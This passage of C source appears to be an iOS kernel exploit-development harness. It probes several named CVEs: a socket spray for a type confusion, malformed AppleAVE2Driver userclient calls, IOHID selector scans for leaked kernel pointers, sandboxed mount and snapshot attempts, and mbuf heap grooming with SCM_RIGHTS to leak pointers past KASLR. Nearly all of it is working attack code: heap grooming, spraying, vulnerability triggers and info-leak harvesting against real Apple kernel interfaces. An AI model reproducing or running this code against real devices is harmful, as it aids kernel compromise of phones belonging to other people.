        int s4 = socket(AF_INET, SOCK_DGRAM, 0);
        int rx4 = socket(AF_INET, SOCK_DGRAM, 0);
        if (s4 >= 0 && rx4 >= 0) {
            int one4 = 1;
            uint8_t iob[8];
            memset(iob, 0x07, sizeof(iob));
            iob[0] = 1;
            setsockopt(s4, IPPROTO_IP, IP_OPTIONS, iob, 8);
            setsockopt(rx4, IPPROTO_IP, IP_RECVOPTS, &one4, sizeof(one4));
            struct sockaddr_in sa4 = {0};
            sa4.sin_family = AF_INET;
            sa4.sin_port = htons(port);
            sa4.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
            bind(rx4, (struct sockaddr *)&sa4, sizeof(sa4));

            static uint8_t pay[2200];
            memset(pay, 'D', sizeof(pay));
            uint8_t rb[4096]; char cb[4096];
            struct iovec iov = { rb, sizeof(rb) };
            struct msghdr mh; memset(&mh, 0, sizeof(mh));
            mh.msg_iov = &iov; mh.msg_iovlen = 1;
            mh.msg_control = cb; mh.msg_controllen = sizeof(cb);

            int hits = 0, total = 0;
            for (int plen = 1; plen <= 2200; plen++) {
                if (sendto(s4, pay, plen, 0,
                           (struct sockaddr *)&sa4, sizeof(sa4)) < 0)
                    continue;
                total++;
                mh.msg_controllen = sizeof(cb);
                ssize_t rr = recvmsg(rx4, &mh, MSG_DONTWAIT);
                if (rr > 0 && mh.msg_controllen > 0) {
                    printf("[i] bnd plen=%d rx=%zd controllen=%u\n",
                           plen, rr, (unsigned)mh.msg_controllen);
                    hits++;
                }
                if (plen % 200 == 0)
                    printf("[i] bnd sweep %d...\n", plen);
            }
            printf("[i] bnd sweep done total=%d hits=%d\n", total, hits);
            close(s4); close(rx4);
        }
    }

    printf("[i] ipv6: sweep done, listening 60s for LAN packets...\n");
    // drain stale queue so only fresh packets show up
    {
        uint8_t db[2048];
        ssize_t dr;
        int drained = 0;
        while ((dr = recv(rx, db, sizeof(db), MSG_DONTWAIT)) > 0) drained++;
        printf("[i] ipv6: drained %d stale datagrams\n", drained);
    }
    // CVE-2026-28972 type confusion: spray unpzone so the OOB read at
    // inpcb+0x230 lands on a live neighbor unpcb, then fire on each.
    // A12 has no MTE -> bogus locus may survive and reach nstat walk.
#ifndef SO_STATISTICS_EVENT
#define SO_STATISTICS_EVENT 0x1123
#endif
    // wake nstat watchers: some UDP/TCP churn first
    {
        int w = socket(AF_INET, SOCK_DGRAM, 0);
        struct sockaddr_in wa = {0};
        wa.sin_family = AF_INET; wa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
        wa.sin_port = htons(45680);
        bind(w, (struct sockaddr *)&wa, sizeof(wa));
        for (int i = 0; i < 64; i++)
            sendto(w, "w", 1, 0, (struct sockaddr *)&wa, sizeof(wa));
        char tmp[64]; recv(w, tmp, sizeof(tmp), MSG_DONTWAIT);
        close(w);
        printf("[i] 28972: nstat wake churn done\n");
    }
    // spray: keep many unpcb allocations alive, then trigger+close each
    enum { NSPRAY = 256 };
    int (*spray)[2] = malloc(NSPRAY * 2 * sizeof(int));
    int ns = 0;
    for (int i = 0; i < NSPRAY; i++) {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, spray[i]) == 0) ns++;
        else break;
    }
    printf("[i] 28972: sprayed %d unix socketpairs\n", ns);
    for (int i = 0; i < ns; i++) {
        int64_t ev = 1;
        setsockopt(spray[i][0], SOL_SOCKET, SO_STATISTICS_EVENT, &ev, sizeof(ev));
        if ((i & 31) == 0) printf("[i] 28972: fired %d/%d\n", i, ns);
    }
    printf("[i] 28972: all fired, closing spray...\n");
    for (int i = 0; i < ns; i++) {
        close(spray[i][0]); close(spray[i][1]);
    }
    free(spray);
    printf("[i] 28972: spray done, kernel alive\n");
    printf("[i] ipv6: all sweeps done\n");
    close(tx);
    close(rx);
}

// ===== CVE-2026-64747: raw AppleAVE2Driver userclient probes =====
// Direct IOConnectCallStructMethod sel1 (IO_Open), 0x6e0-byte struct.
// Bypasses VT dimension clamping: width/height are raw int32 at +0x698/+0x69c.
// 18.7.10 fix adds w>=0 && h>=0 && pixelProduct<=INT32_MAX + 64-bit size calc.
#define AVE_OPEN_IN_SIZE   0x6e0
#define AVE_OPEN_OUT_SIZE  0x28

static io_connect_t ave_open_uc(void)
{
    io_service_t svc = MACH_PORT_NULL;
    io_iterator_t iter = MACH_PORT_NULL;
    CFMutableDictionaryRef match = IOServiceMatching("AppleAVE2Driver");
    kern_return_t kr = IOServiceGetMatchingServices(MACH_PORT_NULL, match, &iter);
    if (kr == KERN_SUCCESS && iter != MACH_PORT_NULL) {
        svc = IOIteratorNext(iter);
        IOObjectRelease(iter);
    }
    if (svc == MACH_PORT_NULL) {
        match = IOServiceMatching("IOService");
        kr = IOServiceGetMatchingServices(MACH_PORT_NULL, match, &iter);
        if (kr == KERN_SUCCESS && iter != MACH_PORT_NULL) {
            io_service_t s;
            while ((s = IOIteratorNext(iter)) != MACH_PORT_NULL) {
                io_name_t cls; IOObjectGetClass(s, cls);
                if (strstr(cls, "AVE")) { svc = s; break; }
                IOObjectRelease(s);
            }
            IOObjectRelease(iter);
        }
    }
    if (svc == MACH_PORT_NULL) { printf("[i] ave-raw: no AppleAVE2 service\n"); return MACH_PORT_NULL; }
    io_connect_t conn = MACH_PORT_NULL;
    for (uint32_t type = 0; type <= 7; type++) {
        kr = IOServiceOpen(svc, mach_task_self(), type, &conn);
        printf("[i] ave-raw: open type=%u kr=0x%x conn=%u\n", type, kr, conn);
        if (kr == KERN_SUCCESS && conn != MACH_PORT_NULL) break;
    }
    IOObjectRelease(svc);
    return conn;
}

static void ave_open_preset(io_connect_t conn, const char *name,
                            int32_t w, int32_t h, int variant)
{
    uint8_t *in = calloc(1, AVE_OPEN_IN_SIZE);
    uint8_t *out = calloc(1, AVE_OPEN_OUT_SIZE);
    if (!in || !out) { free(in); free(out); return; }
    memcpy(in + 0x28, "803.73.1", 9);   // kext version string check
    if (variant == 1) {
        *(uint64_t *)(in + 0x00) = 0x1000;
        *(uint64_t *)(in + 0x08) = 0x1000;
        *(uint64_t *)(in + 0x10) = 0;
    } else if (variant == 2) {
        *(uint64_t *)(in + 0x00) = 0x4000;
        *(uint64_t *)(in + 0x08) = 0x4000;
        *(uint64_t *)(in + 0x10) = 0x1000;
        in[0x38] = 1;
    }
    *(int32_t *)(in + 0x698) = w;
    *(int32_t *)(in + 0x69c) = h;
    size_t outSize = AVE_OPEN_OUT_SIZE;
    printf("[i] ave-raw: open %s v%d %dx%d ...\n", name, variant, w, h);
    kern_return_t kr = IOConnectCallStructMethod(conn, 1, in,
                                               AVE_OPEN_IN_SIZE, out, &outSize);
    printf("[i] ave-raw: %s v%d -> kr=0x%x outSize=0x%zx out0=%016llx\n",
           name, variant, kr, outSize, *(uint64_t *)out);
    free(in); free(out);
}

// ===== CVE-2026-28943: IOHID getProperty kernel-pointer leak probe =====
static void iohid_scan_props(CFTypeRef obj, const char *path, int depth);

static BOOL looks_kptr(uint64_t v)
{
    // kernel text/data on arm64e iOS: 0xfffffff0_xxxxxxxx or 0xfffffe00_xxxxxxxx (heap)
    return (v >= 0xfffffff000000000ULL && v < 0xffffffff00000000ULL) ||
           (v >= 0xfffffe0000000000ULL && v < 0xfffffe8000000000ULL) ||
           (v >= 0xfffffff800000000ULL);
}

static void iohid_scan_data(CFDataRef d, const char *path)
{
    CFIndex len = CFDataGetLength(d);
    const uint8_t *b = CFDataGetBytePtr(d);
    for (CFIndex i = 0; i + 8 <= len; i += 8) {
        uint64_t v; memcpy(&v, b + i, 8);
        if (looks_kptr(v))
            printf("[i] 28943 HIT %s +%ld = 0x%llx\n", path, (long)i, v);
    }
}

static void iohid_scan_props(CFTypeRef obj, const char *path, int depth)
{
    if (!obj || depth > 6) return;
    CFTypeID t = CFGetTypeID(obj);
    if (t == CFDataGetTypeID()) { iohid_scan_data((CFDataRef)obj, path); return; }
    if (t == CFNumberGetTypeID()) {
        long long v = 0;
        if (CFNumberGetValue((CFNumberRef)obj, kCFNumberSInt64Type, &v) && looks_kptr((uint64_t)v))
            printf("[i] 28943 HIT %s = 0x%llx\n", path, (unsigned long long)v);
        return;
    }
    if (t == CFStringGetTypeID() || t == CFBooleanGetTypeID() || t == CFDateGetTypeID()) return;
    if (t == CFDictionaryGetTypeID()) {
        CFDictionaryRef d = (CFDictionaryRef)obj;
        CFIndex n = CFDictionaryGetCount(d);
        const void **keys = malloc(n * sizeof(void *));
        const void **vals = malloc(n * sizeof(void *));
        CFDictionaryGetKeysAndValues(d, keys, vals);
        for (CFIndex i = 0; i < n; i++) {
            char kb[256] = {0};
            if (CFGetTypeID(keys[i]) == CFStringGetTypeID())
                CFStringGetCString((CFStringRef)keys[i], kb, sizeof(kb), kCFStringEncodingUTF8);
            char np[600]; snprintf(np, sizeof(np), "%s.%s", path, kb);
            iohid_scan_props((CFTypeRef)vals[i], np, depth + 1);
        }
        free(keys); free(vals);
        return;
    }
    if (t == CFArrayGetTypeID()) {
        CFArrayRef a = (CFArrayRef)obj;
        CFIndex n = CFArrayGetCount(a);
        for (CFIndex i = 0; i < n && i < 64; i++) {
            char np[600]; snprintf(np, sizeof(np), "%s[%ld]", path, (long)i);
            iohid_scan_props(CFArrayGetValueAtIndex(a, i), np, depth + 1);
        }
    }
}

static void iohid_prop_probe(void)
{
    const char *classes[] = {"IOHIDEventService", "IOHIDInterface", "IOHIDDevice",
                             "IOHIDEventDriver", "IOHIDPointing", "IOHIDKeyboard",
                             "IOHIDSystem", "IOHIDParameter", "IOHIDResource",
                             "IOHIDEventServiceUserClient", "IOHIDDeviceUserClient"};
    for (int c = 0; c < 11; c++) {
        io_iterator_t it = 0;
        kern_return_t kr = IOServiceGetMatchingServices(kIOMainPortDefault,
            IOServiceMatching(classes[c]), &it);
        if (kr != KERN_SUCCESS) { printf("[i] 28943 %s: match kr=0x%x\n", classes[c], kr); continue; }
        int cnt = 0;
        io_service_t s;
        while ((s = IOIteratorNext(it)) != IO_OBJECT_NULL && cnt < 8) {
            cnt++;
            CFMutableDictionaryRef props = NULL;
            kern_return_t pkr = IORegistryEntryCreateCFProperties(s, &props, kCFAllocatorDefault, 0);
            if (pkr == KERN_SUCCESS && props) {
                char path[128]; snprintf(path, sizeof(path), "%s#%d", classes[c], cnt);
                iohid_scan_props(props, path, 0);
                CFRelease(props);
            }
            // also try opening userclient type 0 and type 1
            for (uint32_t t = 0; t < 2; t++) {
                io_connect_t conn = MACH_PORT_NULL;
                if (IOServiceOpen(s, mach_task_self(), t, &conn) == KERN_SUCCESS && conn) {
                    printf("[i] 28943 %s#%d uc type%u OPEN ok\n", classes[c], cnt, t);
                    IOServiceClose(conn);
                }
            }
            IOObjectRelease(s);
        }
        IOObjectRelease(it);
        printf("[i] 28943 %s: %d services scanned\n", classes[c], cnt);
    }
    printf("[i] 28943: prop probe done\n");
}

// ===== CVE-2026-28943 round 2: IOHID userclient selector scan =====
// Registry props had no pointers. The fix removed a kernel address from a
// "report descriptor" log path -- likely a userclient selector returns the
// descriptor buffer address in its output struct. Scan selectors 0..63 on
// every openable IOHID userclient type, dump kernel-range qwords.
static BOOL qword_is_kptr(uint64_t v)
{
    return (v >= 0xfffffff000000000ULL && v < 0xffffffff00000000ULL) ||
           (v >= 0xfffffe0000000000ULL && v < 0xfffffe8000000000ULL);
}

static void iohid_uc_scan(void)
{
    const char *classes[] = {"IOHIDEventService", "IOHIDInterface", "IOHIDDevice",
                             "IOHIDEventDriver", "IOHIDResource"};
    int hits = 0, opened = 0;
    for (int c = 0; c < 5; c++) {
        io_iterator_t it = 0;
        if (IOServiceGetMatchingServices(kIOMainPortDefault,
                IOServiceMatching(classes[c]), &it) != KERN_SUCCESS) continue;
        io_service_t s;
        int cnt = 0;
        while ((s = IOIteratorNext(it)) != IO_OBJECT_NULL && cnt < 6) {
            cnt++;
            for (uint32_t t = 0; t < 4; t++) {
                io_connect_t conn = MACH_PORT_NULL;
                if (IOServiceOpen(s, mach_task_self(), t, &conn) != KERN_SUCCESS || !conn)
                    continue;
                opened++;
                uint8_t in[0x200]; memset(in, 0, sizeof(in));
                uint8_t out[0x400];
                for (uint32_t sel = 0; sel < 64; sel++) {
                    size_t outSize = sizeof(out);
                    kern_return_t kr = IOConnectCallStructMethod(conn, sel,
                                                in, sizeof(in), out, &outSize);
                    if (kr != KERN_SUCCESS) continue;
                    // scan output for kernel pointers
                    for (size_t i = 0; i + 8 <= outSize; i += 8) {
                        uint64_t v; memcpy(&v, out + i, 8);
                        if (qword_is_kptr(v)) {
                            printf("[i] 28943u HIT %s#%d t%u sel%u off%zu = 0x%llx (outSize=0x%zx)\n",
                                   classes[c], cnt, t, sel, i, v, outSize);
                            hits++;
                        }
                    }
                    // also scalar methods
                    uint64_t so[16]; uint32_t sc = 16;
                    kr = IOConnectCallScalarMethod(conn, sel, NULL, 0, so, &sc);
                    if (kr == KERN_SUCCESS) {
                        for (uint32_t i = 0; i < sc; i++) {
                            if (qword_is_kptr(so[i])) {
                                printf("[i] 28943u HIT-S %s#%d t%u sel%u[%u] = 0x%llx\n",
                                       classes[c], cnt, t, sel, i, so[i]);
                                hits++;
                            }
                        }
                    }
                    // mixed method: 1 scalar in, struct out (getProperty style)
                    {
                        uint64_t ms[8]; uint32_t mc = 8;
                        size_t mos = sizeof(out);
                        kr = IOConnectCallMethod(conn, sel, (uint64_t[]){0}, 1,
                                 in, sizeof(in), ms, &mc, out, &mos);
                        if (kr == KERN_SUCCESS) {
                            for (uint32_t i = 0; i < mc; i++) {
                                if (qword_is_kptr(ms[i])) {
                                    printf("[i] 28943u HIT-M %s#%d t%u sel%u s%u = 0x%llx\n",
                                           classes[c], cnt, t, sel, i, ms[i]);
                                    hits++;
                                }
                            }
                            for (size_t i = 0; i + 8 <= mos; i += 8) {
                                uint64_t v; memcpy(&v, out + i, 8);
                                if (qword_is_kptr(v)) {
                                    printf("[i] 28943u HIT-MS %s#%d t%u sel%u off%zu = 0x%llx\n",
                                           classes[c], cnt, t, sel, i, v);
                                    hits++;
                                }
                            }
                        }
                    }
                }
                IOServiceClose(conn);
            }
            IOObjectRelease(s);
        }
        IOObjectRelease(it);
    }
    printf("[i] 28943u: uc scan done hits=%d opened=%d\n", hits, opened);
}

// ===== CVE-2026-28951 reachability: mount/fs_snapshot probes =====
// mount_common 18.7.9 fix: on MNT_UPDATE of a mount with MNT_SNAPSHOT
// (0x40000000), force flags bits 0x200018 (NOSUID|NODEV|IGNORE_OWNERSHIP)
// to the mount's existing values. Probe whether sandboxed app can reach
// mount update / fs_snapshot ops at all.
#define MNT_RDONLY_       0x00000001
#define MNT_NOEXEC_       0x00000004
#define MNT_NOSUID_       0x00000008
#define MNT_NODEV_        0x00000010
#define MNT_REMOVABLE_    0x00000200
#define MNT_UPDATE_       0x00010000
#define MNT_RELOAD_       0x00040000
#define MNT_FORCE_        0x00080000
#define MNT_DONTBROWSE_   0x00100000
#define MNT_IGNORE_OWNERSHIP_ 0x00200000
#define MNT_NOFOLLOW_     0x08000000
#define MNT_SNAPSHOT_     0x40000000
#define SYS_mount_        167
#define SYS_fmount_       526
#define SYS_fs_snapshot_  518
#define SNAP_OP_CREATE_   0x01
#define SNAP_OP_DELETE_   0x02
#define SNAP_OP_RENAME_   0x03
#define SNAP_OP_MOUNT_    0x04
#define SNAP_OP_REVERT_   0x05
#define SNAP_OP_ROOT_     0x06

static void mount_probe(void)
{
    printf("[i] mnt: uid=%d euid=%d\n", getuid(), geteuid());
    const char *paths[] = {"/", "/private/var", "/tmp", "/var", "/private/var/mobile"};
    int upds[] = {
        MNT_UPDATE_,
        MNT_UPDATE_ | MNT_RDONLY_ | MNT_NOSUID_ | MNT_NODEV_,
        MNT_UPDATE_ | MNT_RDONLY_ | MNT_NOSUID_ | MNT_NODEV_ | MNT_NOEXEC_ | MNT_IGNORE_OWNERSHIP_,
        MNT_UPDATE_ | MNT_NOSUID_ | MNT_NODEV_ | MNT_RDONLY_ | MNT_SNAPSHOT_,
    };
    for (int p = 0; p < 5; p++) {
        for (int f = 0; f < 4; f++) {
            errno = 0;
            int r = syscall(SYS_mount_, "apfs", paths[p], upds[f], NULL);
            printf("[i] mnt: mount apfs %s upd fl=0x%x -> r=%d errno=%d\n",
                   paths[p], upds[f], r, errno);
        }
    }
    // fmount: mount on fd of a directory
    int dfd = open("/tmp", O_RDONLY);
    if (dfd >= 0) {
        errno = 0;
        int r = syscall(SYS_fmount_, "apfs", dfd, 0, NULL);
        printf("[i] mnt: fmount apfs /tmp fd -> r=%d errno=%d\n", r, errno);
        close(dfd);
    }
    // fs_snapshot probes: CREATE on /tmp dirfd, then MOUNT guesses
    int tfd = open("/tmp", O_RDONLY);
    int rfd = open("/", O_RDONLY);
    if (tfd >= 0) {
        errno = 0;
        int r = syscall(SYS_fs_snapshot_, SNAP_OP_CREATE_, tfd, "avetsnap", NULL, NULL, 0);
        printf("[i] snap: create /tmp/avetsnap -> r=%d errno=%d\n", r, errno);
        errno = 0;
        r = syscall(SYS_fs_snapshot_, 0x77, tfd, NULL, NULL, NULL, 0); // invalid op probe
        printf("[i] snap: badop -> r=%d errno=%d\n", r, errno);
        close(tfd);
    }
    if (rfd >= 0) {
        errno = 0;
        int r = syscall(SYS_fs_snapshot_, SNAP_OP_CREATE_, rfd, "avetsnap", NULL, NULL, 0);
        printf("[i] snap: create /avetsnap -> r=%d errno=%d\n", r, errno);
        // try mounting the well-known iOS boot snapshot name patterns
        const char *snaps[] = {"com.apple.os.update-0123456789ABCDEF0123456789ABCDEF01234567",
                               "com.apple.os.update-MSUPrepareUpdate",
                               "avetsnap"};
        char mntdir[256];
        snprintf(mntdir, sizeof(mntdir), "%s/snapmnt", NSTemporaryDirectory().fileSystemRepresentation);
        mkdir(mntdir, 0755);
        for (int s = 0; s < 3; s++) {
            errno = 0;
            int r2 = syscall(SYS_fs_snapshot_, SNAP_OP_MOUNT_, rfd, snaps[s], mntdir, NULL,
                             0x0830001d); // SNAPSHOT_MNT_VALIDMASK
            printf("[i] snap: mount %s -> r=%d errno=%d\n", snaps[s], r2, errno);
        }
        close(rfd);
    }
    printf("[i] mnt: probes done\n");
}

static void ave_raw_probes(void)
{
    io_connect_t conn = ave_open_uc();
    if (conn == MACH_PORT_NULL) return;
    struct { const char *n; int32_t w, h; } cases[] = {
        {"control",   1920, 1080},
        {"neg-1x-1",  -1, -1},
        {"neg-1x1080",-1, 1080},
        {"neg-1080x-1",1080, -1},
        {"min-x2",    INT32_MIN, 2},
        {"max-x2",    INT32_MAX, 2},
        {"a46341",    46341, 46341},
        {"a65535",    65535, 65535},
        {"w1Gx2",     0x40000000, 2},
        {"w46340x46340", 46340, 46340},
        {"w65535x32768", 65535, 32768},
        {"w32768x65535", 32768, 65535},
    };
    for (unsigned i = 0; i < sizeof(cases)/sizeof(cases[0]); i++) {
        ave_open_preset(conn, cases[i].n, cases[i].w, cases[i].h, 0);
        usleep(100000);
    }
    ave_open_preset(conn, "pos-v1", 1920, 1080, 1);
    ave_open_preset(conn, "neg-v1", -1, -1, 1);
    ave_open_preset(conn, "neg-v2", -1, -1, 2);
    IOServiceClose(conn);
    printf("[i] ave-raw: probes done\n");
}

static void pin_cpu0(void)
{
    // Per-cpu zalloc magazines: keep groom frees and leak allocs on same CPU.
    integer_t cpu = 0;
    kern_return_t kr = thread_policy_set(mach_thread_self(),
                                       THREAD_AFFINITY_POLICY,
                                       (thread_policy_t)&cpu, 1);
    printf("[i] 43654g: affinity cpu0 kr=%d\n", kr);
}

// ===== CVE-2026-43654: CMSG padding heap info leak =====
// sbcreatecontrol never zeroes CMSG_SPACE-CMSG_LEN padding; stale mbuf heap
// bytes leak into recvmsg control buffer. Local UDP loopback, unprivileged.
static void cmsg_leak_test(void)
{
    int udp = socket(AF_INET, SOCK_DGRAM, 0);
    if (udp < 0) { printf("[i] 43654: socket errno=%d\n", errno); return; }
    int on = 1;
    int r1 = setsockopt(udp, IPPROTO_IP, IP_RECVTTL, &on, sizeof(on));
    int e1 = errno;
    int r2 = setsockopt(udp, IPPROTO_IP, 27 /* IP_RECVTOS */, &on, sizeof(on));
    int e2 = errno;
    printf("[i] 43654: recvttl=%d/%d tos=%d/%d\n", r1, e1, r2, e2);

    struct sockaddr_in sa = {0};
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    sa.sin_port = htons(45679);
    if (bind(udp, (struct sockaddr *)&sa, sizeof(sa)) < 0) {
        printf("[i] 43654: bind errno=%d\n", errno);
        close(udp); return;
    }

    int nz = 0, tot = 0;
    for (int round = 0; round < 20; round++) {
        if (sendto(udp, "x", 1, 0, (struct sockaddr *)&sa, sizeof(sa)) < 0)
            continue;
        unsigned char ctrl[1024];
        char buf[64];
        struct iovec iov = { buf, sizeof(buf) };
        struct msghdr m; memset(&m, 0, sizeof(m));
        m.msg_iov = &iov; m.msg_iovlen = 1;
        m.msg_control = ctrl; m.msg_controllen = sizeof(ctrl);
        ssize_t n = recvmsg(udp, &m, 0);
        if (n < 0) { printf("[i] 43654: recv errno=%d\n", errno); continue; }
        for (struct cmsghdr *c = CMSG_FIRSTHDR(&m); c;
             c = CMSG_NXTHDR(&m, c)) {
            size_t dlen = c->cmsg_len - ((char *)CMSG_DATA(c) - (char *)c);
            size_t pad = CMSG_SPACE(dlen) - c->cmsg_len;
            if (pad > 0 && pad <= 8) {
                unsigned char *ps = (unsigned char *)c + c->cmsg_len;
                int has = 0;
                for (size_t i = 0; i < pad; i++) if (ps[i]) has = 1;
                printf("[i] 43654 r%d lvl=%d type=%d len=%zu pad=%zu: %02x%02x%02x%02x\n",
                       round, c->cmsg_level, c->cmsg_type, (size_t)c->cmsg_len, pad,
                       ps[0], pad > 1 ? ps[1] : 0, pad > 2 ? ps[2] : 0,
                       pad > 3 ? ps[3] : 0);
                tot++;
                if (has) nz++;
            }
        }
    }
    printf("[i] 43654: leak done nonzero=%d/%d\n", nz, tot);
    close(udp);
}

// ===== CVE-2026-43654 groom: SCM_RIGHTS fileglob* -> heap KASLR =====
// Port of apple-lol groom_kaslr.c. Strategy: saturate mbuf zone with
// SCM_RIGHTS cmsgs carrying fileglob* pointers, free them (zfree_nozero
// keeps data), then leak CMSG padding which overlaps stale pointer bytes.
#ifndef SO_TIMESTAMP_MONOTONIC
#define SO_TIMESTAMP_MONOTONIC 0x0800
#endif
#ifndef SO_TIMESTAMP
#define SO_TIMESTAMP 0x0400
#endif

#define GROOM_PAIRS 64
#define GROOM_ROUNDS 8

static void groom_mbufs(int nfds, int pairs_n)
{
    int gfds[64];
    for (int i = 0; i < nfds; i++) {
        gfds[i] = open("/dev/null", O_RDONLY);
        if (gfds[i] < 0) gfds[i] = socket(AF_INET, SOCK_DGRAM, 0);
    }
    int (*pairs)[2] = malloc(pairs_n * 2 * sizeof(int));
    int n = 0;
    size_t ctl_len = CMSG_SPACE(nfds * sizeof(int));
    for (int i = 0; i < pairs_n; i++) {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, pairs[i]) < 0) break;
        char dummy = 'X';
        struct iovec iov = { &dummy, 1 };
        char *ctrl = calloc(1, ctl_len);
        struct msghdr msg; memset(&msg, 0, sizeof(msg));
        msg.msg_iov = &iov; msg.msg_iovlen = 1;
        msg.msg_control = ctrl; msg.msg_controllen = ctl_len;
        struct cmsghdr *cm = CMSG_FIRSTHDR(&msg);
        cm->cmsg_level = SOL_SOCKET;
        cm->cmsg_type = SCM_RIGHTS;
        cm->cmsg_len = CMSG_LEN(nfds * sizeof(int));
        memcpy(CMSG_DATA(cm), gfds, nfds * sizeof(int));
        if (sendmsg(pairs[i][0], &msg, 0) < 0) { close(pairs[i][0]); close(pairs[i][1]); free(ctrl); continue; }
        free(ctrl);
        n++;
    }
    printf("[i] 43654g: groomed %d socketpairs SCM_RIGHTS nfds=%d\n", n, nfds);
    for (int i = 0; i < n; i++) {
        char dummy; struct iovec iov = { &dummy, 1 };
        char ctrl[512]; struct msghdr msg; memset(&msg, 0, sizeof(msg));
        msg.msg_iov = &iov; msg.msg_iovlen = 1;
        msg.msg_control = ctrl; msg.msg_controllen = sizeof(ctrl);
        recvmsg(pairs[i][1], &msg, 0);
        close(pairs[i][0]); close(pairs[i][1]);
    }
    for (int i = 0; i < nfds; i++) close(gfds[i]);
    free(pairs);
    printf("[i] 43654g: freed, magazine holds stale fileglob*\n");
}

// one leak round; sweeps ctrl buffer size (kernel alloc zone) and payload.
// mode bit0: extra timestamp cmsg ; ctrl size cycles 128/256/512.
static void leak_round_g(int mode)
{
    static const size_t csizes[] = {128, 256, 512, 1024};
    size_t cs = csizes[mode & 3];
    int udp = socket(AF_INET, SOCK_DGRAM, 0);
    if (udp < 0) return;
    int on = 1;
    setsockopt(udp, IPPROTO_IP, IP_RECVTTL, &on, sizeof(on));
    setsockopt(udp, IPPROTO_IP, 27 /* IP_RECVTOS */, &on, sizeof(on));
    if (mode & 4) setsockopt(udp, SOL_SOCKET, SO_TIMESTAMP_MONOTONIC, &on, sizeof(on));
    struct sockaddr_in sa = {0};
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    sa.sin_port = htons(45678);
    if (bind(udp, (struct sockaddr *)&sa, sizeof(sa)) < 0) { close(udp); return; }
    int sender = socket(AF_INET, SOCK_DGRAM, 0);
    char payload[24]; memset(payload, 'G', sizeof(payload));
    sendto(sender, payload, sizeof(payload), 0, (struct sockaddr *)&sa, sizeof(sa));
    close(sender);
    unsigned char *ctrl = malloc(cs); char buf[64];
    memset(ctrl, 0, cs);
    struct iovec iov = { buf, sizeof(buf) };
    struct msghdr m; memset(&m, 0, sizeof(m));
    m.msg_iov = &iov; m.msg_iovlen = 1;
    m.msg_control = ctrl; m.msg_controllen = cs;
    if (recvmsg(udp, &m, 0) > 0) {
        char *base = (char *)ctrl;
        for (struct cmsghdr *c = CMSG_FIRSTHDR(&m); c;
             c = CMSG_NXTHDR(&m, c)) {
            size_t dlen = c->cmsg_len - ((char *)CMSG_DATA(c) - (char *)c);
            size_t pad = CMSG_SPACE(dlen) - c->cmsg_len;
            if (pad > 0 && pad <= 8) {
                long off = (char *)c - base;
                unsigned char *ps = (unsigned char *)c + c->cmsg_len;
                printf("[i] 43654g c%zu m%d off=%ld lvl=%d type=%d pad=%zu: %02x%02x%02x%02x%02x%02x%02x%02x\n",
                       cs, mode, off, c->cmsg_level, c->cmsg_type, pad,
                       ps[0], pad>1?ps[1]:0, pad>2?ps[2]:0, pad>3?ps[3]:0,
                       pad>4?ps[4]:0, pad>5?ps[5]:0, pad>6?ps[6]:0, pad>7?ps[7]:0);
            }
            // interior dump for IP cmsgs (covers cmsg_len>data case)
            if (c->cmsg_level == IPPROTO_IP && dlen >= 1 && dlen < 8) {
                unsigned char *d = (unsigned char *)CMSG_DATA(c);
                printf("[i] 43654g c%zu d%d off=%ld type=%d dlen=%zu: %02x%02x%02x%02x%02x%02x%02x%02x\n",
                       cs, mode, (long)((char *)c - base), c->cmsg_type, dlen,
                       d[0], dlen>1?d[1]:0, dlen>2?d[2]:0, dlen>3?d[3]:0,
                       dlen>4?d[4]:0, dlen>5?d[5]:0, dlen>6?d[6]:0, dlen>7?d[7]:0);
            }
        }
    }
    free(ctrl);
    close(udp);
}

static void groom_kaslr_probe(void)
{
    pin_cpu0();
    // nfds variants -> different SCM_RIGHTS mbuf sizes/zones
    int nfds_list[] = {4, 8, 16, 32};
    for (int g = 0; g < 4; g++) {
        printf("[i] 43654g: === groom variant nfds=%d ===\n", nfds_list[g]);
        groom_mbufs(nfds_list[g], GROOM_PAIRS);
        for (int r = 0; r < GROOM_ROUNDS; r++) {
            leak_round_g(r);
            leak_round_g(r | 4);
        }
    }
    printf("[i] 43654g: groom leak done\n");
}

// ===== in_mcast.c 18.7.10 fix probe: ip_moptions membership/filter array OOB =====
// 18.7.10 added bounds checks in the in_mcast leave/commit paths
// (imo_membership/imo_mfilters array surgery in inp_leave_group/inm_merge).
// Hammer every multicast sockopt incl. source filters + join/leave races.
#include <netinet/in.h>
#include <arpa/inet.h>

static volatile int g_mcast_stop = 0;

static void mcast_one(int s, int iter)
{
    struct ip_mreq mreq;
    struct ip_mreq_source msrc;
    struct group_req gr;
    struct group_source_req gsr;
    char gbuf[32];

    memset(&mreq, 0, sizeof(mreq));
    memset(&msrc, 0, sizeof(msrc));
    memset(&gr, 0, sizeof(gr));
    memset(&gsr, 0, sizeof(gsr));

    // group addr varies per iter -> forces imo_grow past IP_MIN_MEMBERSHIPS
    snprintf(gbuf, sizeof(gbuf), "239.1.%d.%d", (iter / 250) & 0xff, iter % 250);
    inet_pton(AF_INET, gbuf, &mreq.imr_multiaddr.s_addr);
    mreq.imr_interface.s_addr = htonl(INADDR_ANY);

    msrc.imr_multiaddr = mreq.imr_multiaddr;
    msrc.imr_sourceaddr.s_addr = htonl(0x0a000001 + (iter % 200));
    msrc.imr_interface = mreq.imr_interface;

    gr.gr_interface = 0;
    gr.gr_group.ss_family = AF_INET;
    ((struct sockaddr_in *)&gr.gr_group)->sin_addr = mreq.imr_multiaddr;
    ((struct sockaddr_in *)&gr.gr_group)->sin_len = sizeof(struct sockaddr_in);

    gsr.gsr_interface = 0;
    gsr.gsr_group = gr.gr_group;
    gsr.gsr_source.ss_family = AF_INET;
    ((struct sockaddr_in *)&gsr.gsr_source)->sin_addr = msrc.imr_sourceaddr;
    ((struct sockaddr_in *)&gsr.gsr_source)->sin_len = sizeof(struct sockaddr_in);

    int lvl = IPPROTO_IP;
    // join variants
    setsockopt(s, lvl, IP_ADD_MEMBERSHIP, &mreq, sizeof(mreq));
    setsockopt(s, lvl, MCAST_JOIN_GROUP, &gr, sizeof(gr));
    setsockopt(s, lvl, IP_ADD_SOURCE_MEMBERSHIP, &msrc, sizeof(msrc));
